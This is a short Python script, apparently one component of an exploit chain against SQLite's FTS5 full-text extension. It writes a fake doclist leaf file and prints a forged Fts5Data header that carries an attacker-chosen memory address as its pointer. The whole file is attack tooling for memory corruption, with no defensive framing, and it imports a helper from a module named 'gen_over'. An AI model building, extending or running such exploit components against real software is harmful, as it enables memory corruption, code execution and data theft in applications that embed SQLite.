#!/usr/bin/env python3
"""Build a fake FTS5 doclist leaf and the 16-byte Fts5Data header.
  header = <QII> (p, nn, szLeaf); fake leaf file has, at --offset, one entry:
  varint(delta_rowid) varint(nPos<<1) poslist[0x02] (valid for phrase check).
Prints the header as hex on stdout.
Usage: make_fake_leaf.py <leaf.bin> --p 0xADDR [--delta 0x1122334455] [--offset 14]
"""
import argparse, os, struct, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from gen_over import wrvar

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("leaf")
    ap.add_argument("--p", required=True)
    ap.add_argument("--delta", default="0x1122334455")
    ap.add_argument("--offset", type=int, default=14)
    a = ap.parse_args()
    p = int(a.p, 0); delta = int(a.delta, 0)
    entry = wrvar(delta) + bytes([0x02, 0x02])   # size varint nPos=1 ; poslist [0x02]
    leaf = b"\x00" * a.offset + entry
    open(a.leaf, "wb").write(leaf)
    nn = len(leaf)
    print(struct.pack("<QII", p, nn, nn).hex())

if __name__ == "__main__":
    main()
